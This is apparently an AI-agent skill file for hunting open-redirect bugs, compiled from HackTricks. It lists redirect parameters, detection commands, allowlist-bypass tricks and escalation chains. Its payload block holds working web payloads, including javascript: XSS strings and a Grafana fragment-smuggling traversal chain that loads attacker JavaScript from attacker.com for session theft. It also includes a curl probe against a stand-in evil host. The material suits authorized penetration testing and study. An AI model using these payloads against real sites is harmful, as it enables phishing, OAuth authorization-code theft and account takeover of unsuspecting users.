---
name: open-redirect
description: Open redirect — unvalidated redirect targets in redirect_uri/returnUrl/next parameters and Location headers. Covers allowlist-bypass parser tricks, protocol-relative and backslash confusion, and chains that steal OAuth authorization codes, pivot to javascript: XSS, or enable convincing phishing. Triggers: a parameter controlling a post-login or post-action redirect, OAuth/SSO return URLs. Use when the app forwards users to a URL derived from input — a key chain link toward OAuth-token theft and ATO.
---

# open-redirect — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `open-redirect.md`

## Cross-references (full text lives in the sibling skill)

- `client-side-path-traversal.md` — primary home: `client-side-path-traversal` skill
- `dom-xss.md` — primary home: `xss` skill
- `oauth-to-account-takeover.md` — primary home: `oauth` skill
- `pocs-and-polygloths-cheatsheet.md` — primary home: `misc` skill
- `reverse-tab-nabbing.md` — primary home: `tabnabbing` skill
- `saml-basics.md` — primary home: `saml` skill
- `url-format-bypass.md` — primary home: `ssrf` skill
- `web-vulns-list.md` — primary home: `misc` skill

## Cards

<!-- card:open-redirect.md -->
### ▸ Open Redirect (+ XSS / OAuth / traversal pivots)
*source: `methodology/cards/vuln/open-redirect.md`*

# Open Redirect (+ XSS / OAuth / traversal pivots)

`pentesting-web/open-redirect.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/open-redirect.md)

> An app redirects to a user-controlled destination without proper allowlisting, enabling off-site navigation that pivots to javascript:-scheme XSS, OAuth authorization-code/token theft (ATO), and fragment-smuggling + path-traversal chains against SPA redirect gadgets.

## Fire when you see (fingerprints)
- Redirect parameters: next, url, target, rurl, dest, destination, redir, redirect_uri, redirect_url, redirect, return, returnTo, return_to, continue, checkout_url, go, goto, callback_url, image_url, u, q, link, src, location, ReturnUrl, RedirectUrl (full list in page)
- Response Location header echoing the input param
- OAuth/SSO redirect_uri / returnTo / RelayState allowlists
- Path-style redirectors /redirect/{payload}, /out/{payload}, /cgi-bin/redirect.cgi
- Client-side sinks: location.assign/replace/href, window.open, history.pushState/replaceState, meta refresh, URLSearchParams(location.search).get('next')
- Go url.Parse + raw redirect; Next.js dynamic redirect destinations


## Detection
- curl -s -I 'https://target/redirect?url=//evil.example' | grep -i '^Location:'
- Gather historical URLs (gau/waybackurls/katana/hakrawler), grep redirect params, fuzz with OpenRedireX -p payloads.txt -k FUZZ
- rg sinks in built JS: location.(assign|replace|href)|window.open|history.(pushState|replaceState)|returnUrl|return_to|continue|next=
- Grep for meta-refresh and JS-location redirects (exploitable for phishing even without Location header)
- Repeat SSO attack with victim already authenticated to IdP — silent approval turns 'needs login' into one-click code/token leak


## Exploitation
- Host-notation bypass to loopback/internal: 127.1, 2130706433, 0x7f000001, 017700000001, [::1], [::ffff:127.0.0.1], trailing-dot/casing, wildcard DNS (lvh.me, 127.0.0.1.sslip.io, traefik.me, localtest.me)
- Scheme-relative //attacker.tld reuses current scheme and navigates off-site
- Userinfo trick https://trusted.tld@attacker.tld/ defeats contains/startswith checks
- Backslash confusion https://trusted.tld\@attacker.tld (backend treats \ as path, browser normalizes to / → userinfo)
- Parser-differential https://trusted.example[@attacker.example / %5B variant
- javascript: scheme → XSS after redirect (many filter bypasses via CRLF, comments, encoding)
- SVG upload with onload=window.location=...
- OAuth/OIDC: abuse open redirector in redirect_uri to leak authorization code/token → account takeover
- Grafana-style fragment smuggling: redirectTo=/%23/..//\//attacker.com — validator sees Path=/ Fragment=..., but Location built from unsanitized string emits Location: /\//attacker.com
- SPA client-side traversal: /dashboard/script/%253f%2f..%2f..%2f..%2fuser/auth-tokens/rotate — validator checks decoded/cleaned path, returns original encoded string, browser walks traversal to redirect gadget → fetch attacker JS → session theft/ATO


## Escalation
- Open redirect → reflected/DOM XSS via javascript: scheme
- Open redirect in OAuth redirect_uri → auth-code/token leak → account takeover
- Fragment-smuggle + traversal → coerce dashboard script loader to fetch attacker JS → full XSS/ATO (Grafana CVE-2025-6023)
- CSRF-defense redirect preserving/exposing security-sensitive state


## Bypasses
- Validate parsed URL but redirect raw input → encoded delimiters / parser mismatch bring attacker origin back
- Regex/glob allowlist instead of exact match → unescaped dots become wildcards (appXexample.com); Authentik CVE-2024-52289
- Wildcard host check https://app.example.com/* exploitable when any allowed path has open redirect/upload/script sink
- Prefix/suffix flaws: https://trusted.example.evil.example/ , https://evil.example/trusted.example
- Path-only acceptance: /\\evil.example , /..//evil.example
- javascript word-filter bypass via CRLF java%0d%0ascript:, double-encode javascript://%250Aalert(1), bypass FILTER_VALIDATE_URL
- Go url.Parse ignoring URL.Fragment; SPA decode-validate-return-original


## Payloads
```
//attacker.tld
https://trusted.example@evil.example/
https://trusted.example\@evil.example/
https://trusted.example[@attacker.example
javascript://%250Aalert(1)//?1
jaVAscript://whitelisted.com//%0d%0aalert(1);//
GET /user/auth-tokens/rotate?redirectTo=/%23/..//\//attacker.com
https://<grafana>/dashboard/script/%253f%2f..%2f..%2f..%2f..%2f..%2fuser%2fauth-tokens%2frotate%3fredirectTo%3d%2f%2523%2f..%2f%2f%5c%2fattacker.com%2fmodule.js
```


## Tools
- gau / waybackurls / katana / hakrawler
- OpenRedireX (fuzzer)
- Oralyzer (single-target, wayback mining, CRLF-assisted triage)
- ripgrep
- Burp


## Notes
- Treat every redirect_uri/returnTo/RelayState allowlist as high-value even when it looks strict.
- Meta-refresh / JS-location redirects with no Location header are still phishing-exploitable and sometimes chainable.
- For the Grafana chain the attacker origin must serve the module JS with permissive CORS so the browser executes it.
- Don't assume a redirect inside a CSRF defense is harmless — it can preserve/expose sensitive state.


## Related
- ssrf url-format-bypass
- oauth-to-account-takeover
- nextjs.md (redirect footguns)
- DOM-based open redirection (PortSwigger)
- CSRF validation bypass via open redirect

---

